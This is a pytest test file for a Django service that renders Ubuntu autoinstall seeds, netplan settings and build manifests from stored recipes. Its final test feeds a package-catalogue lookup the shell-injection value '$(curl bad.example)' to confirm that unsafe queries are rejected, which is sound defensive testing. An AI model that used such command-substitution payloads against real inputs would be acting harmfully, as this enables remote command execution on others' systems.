"""The recipe renderer is deterministic and is the contract the builder consumes."""
from __future__ import annotations

import pytest
from apps.builds.models import BuildRecipe
from apps.builds.services import catalogue_packages, render_autoinstall, render_manifest, render_seed

pytestmark = pytest.mark.django_db


def test_dhcp_recipe_renders_autoinstall():  # noqa: ANN201
    recipe = BuildRecipe.objects.create(name="slim-dhcp", network_mode="dhcp", hostname="nestbox")
    doc = render_autoinstall(recipe)
    assert doc["version"] == 1
    assert doc["identity"]["hostname"] == "nestbox"
    ethernet = doc["network"]["ethernets"]["all-ethernet"]
    assert ethernet["dhcp4"] is True
    assert ethernet["match"] == {"name": "en*"}
    # Only packages present on the ISO: a failed mirror download must not abort the install.
    assert "openssh-server" in doc["packages"]
    assert not any("docker" in pkg for pkg in doc["packages"])
    assert doc["storage"]["layout"]["name"] == "direct"


def test_static_recipe_renders_netplan():  # noqa: ANN201
    recipe = BuildRecipe.objects.create(
        name="slim-static",
        network_mode="static",
        address="10.0.0.5/24",
        gateway="10.0.0.1",
        dns=["10.0.0.2", "1.1.1.1"],
    )
    doc = render_autoinstall(recipe)
    ethernet = doc["network"]["ethernets"]["all-ethernet"]
    assert ethernet["dhcp4"] is False
    assert ethernet["match"] == {"name": "en*"}
    assert ethernet["addresses"] == ["10.0.0.5/24"]
    assert ethernet["nameservers"]["addresses"] == ["10.0.0.2", "1.1.1.1"]


def test_seed_is_stable():  # noqa: ANN201
    recipe = BuildRecipe.objects.create(name="stable", network_mode="dhcp")
    first = render_seed(recipe)
    second = render_seed(recipe)
    assert first["sha256"] == second["sha256"]
    assert set(first) == {"autoinstall.yaml", "user-data", "meta-data", "sha256"}
    assert first["user-data"].startswith("#cloud-config")
    assert "instance-id" in first["meta-data"]


def test_seed_carries_autoinstall_inside_user_data():  # noqa: ANN201
    """subiquity only reads the autoinstall document from user-data, not from a sibling file."""
    recipe = BuildRecipe.objects.create(name="seed-shape", network_mode="dhcp")
    seed = render_seed(recipe)
    assert seed["user-data"].startswith("#cloud-config")
    assert "\nautoinstall:" in seed["user-data"]
    assert "user-data:" in seed["user-data"]  # the target's cloud-config travels nested


def test_builds_render_only_iso_artefacts():  # noqa: ANN201
    """Deployment renderers live in provisioning; builds must not grow into a second copy."""
    from apps.builds import services

    for name in ("render_install_script", "render_brev_setup", "render_proxmox_plan"):
        assert not hasattr(services, name)

    recipe = BuildRecipe.objects.create(name="iso-only", network_mode="dhcp")
    artefacts = services.render_all(recipe)
    assert set(artefacts) == {"seed", "manifest.json", "warnings"}
    assert set(artefacts["seed"]) == {"autoinstall.yaml", "user-data", "meta-data", "sha256"}


def test_launch_queues_a_job_without_claiming_success():  # noqa: ANN201
    from apps.builds.models import BuildJob
    from django.contrib.auth import get_user_model
    from rest_framework.test import APIClient

    admin = get_user_model().objects.create_superuser("build-admin", "build@example.test", "x")
    recipe = BuildRecipe.objects.create(name="queued-build", network_mode="dhcp")

    client = APIClient()
    client.force_authenticate(admin)
    response = client.post("/api/v1/builds/jobs/launch/", {"recipe": recipe.pk}, format="json")

    assert response.status_code == 201
    assert response.json()["state"] == "queued"
    assert BuildJob.objects.get(pk=response.json()["id"]).state == "queued"


def test_recipe_carries_repositories_tools_and_mcp_without_exposing_key_in_manifest():  # noqa: ANN201
    recipe = BuildRecipe.objects.create(
        name="private-tooling",
        repositories=[{"name": "artgate", "url": "https://packages.example.test/apt", "suite": "stable", "key": "private-key"}],
        post_install_packages=["artgate-cli", "jq"],
        agent_tools=[{"name": "git", "enabled": True}],
        mcp_servers=[{"name": "nestbox", "transport": "http", "url": "http://mcp-hub/mcp"}],
    )
    cloud_config = render_seed(recipe)["user-data"]
    manifest = render_manifest(recipe)
    assert "private-key" in cloud_config
    assert manifest["repositories"] == [{"name": "artgate", "url": "https://packages.example.test/apt", "suite": "stable"}]
    assert manifest["post_install_packages"] == ["artgate-cli", "jq"]
    assert manifest["mcp_servers"][0]["name"] == "nestbox"


def test_package_catalogue_rejects_unsafe_query_without_running_a_manager():  # noqa: ANN201
    result = catalogue_packages("ubuntu", "$(curl bad.example)")
    assert result["available"] is False
    assert result["packages"] == []
